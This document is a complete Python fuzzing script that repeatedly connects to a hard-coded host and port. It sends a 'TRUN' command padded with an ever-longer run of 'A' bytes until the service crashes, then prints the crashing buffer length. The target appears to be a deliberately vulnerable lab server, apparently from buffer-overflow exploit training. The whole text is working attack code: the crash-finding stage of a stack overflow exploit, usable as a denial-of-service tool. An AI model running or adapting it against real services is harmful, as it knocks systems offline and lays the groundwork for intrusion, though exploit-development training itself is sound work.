#!/usr/bin/python3
import socket, sys, time

TARGET_IP   = '10.10.1.129'
TARGET_PORT = 9999
STEP        = 100          # bytes added each iteration
MAX_LEN     = 8000         # raise if you still don't see a crash

payload_len = 0

while payload_len < MAX_LEN:
    payload_len += STEP
    buff = b'A' * payload_len          # growing buffer

    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(2)                # fail fast if no response
        s.connect((TARGET_IP, TARGET_PORT))

        # Send the vulnerable command
        s.sendall(b'TRUN /.:/' + buff)

        # *** Force a read *** – if the server has died we get an error/timeout
        try:
            _ = s.recv(1024)           # we don't care about the data, only the exception
        except socket.timeout:
            # No data returned – the server likely crashed or closed the socket
            raise ConnectionResetError

        s.close()
        time.sleep(0.3)                # small pause before next iteration

    except (socket.error, ConnectionResetError, ConnectionAbortedError):
        print(f"Fuzzing crashed vulnerable server at {payload_len} bytes")
        sys.exit(0)

print("Reached max length without a crash")

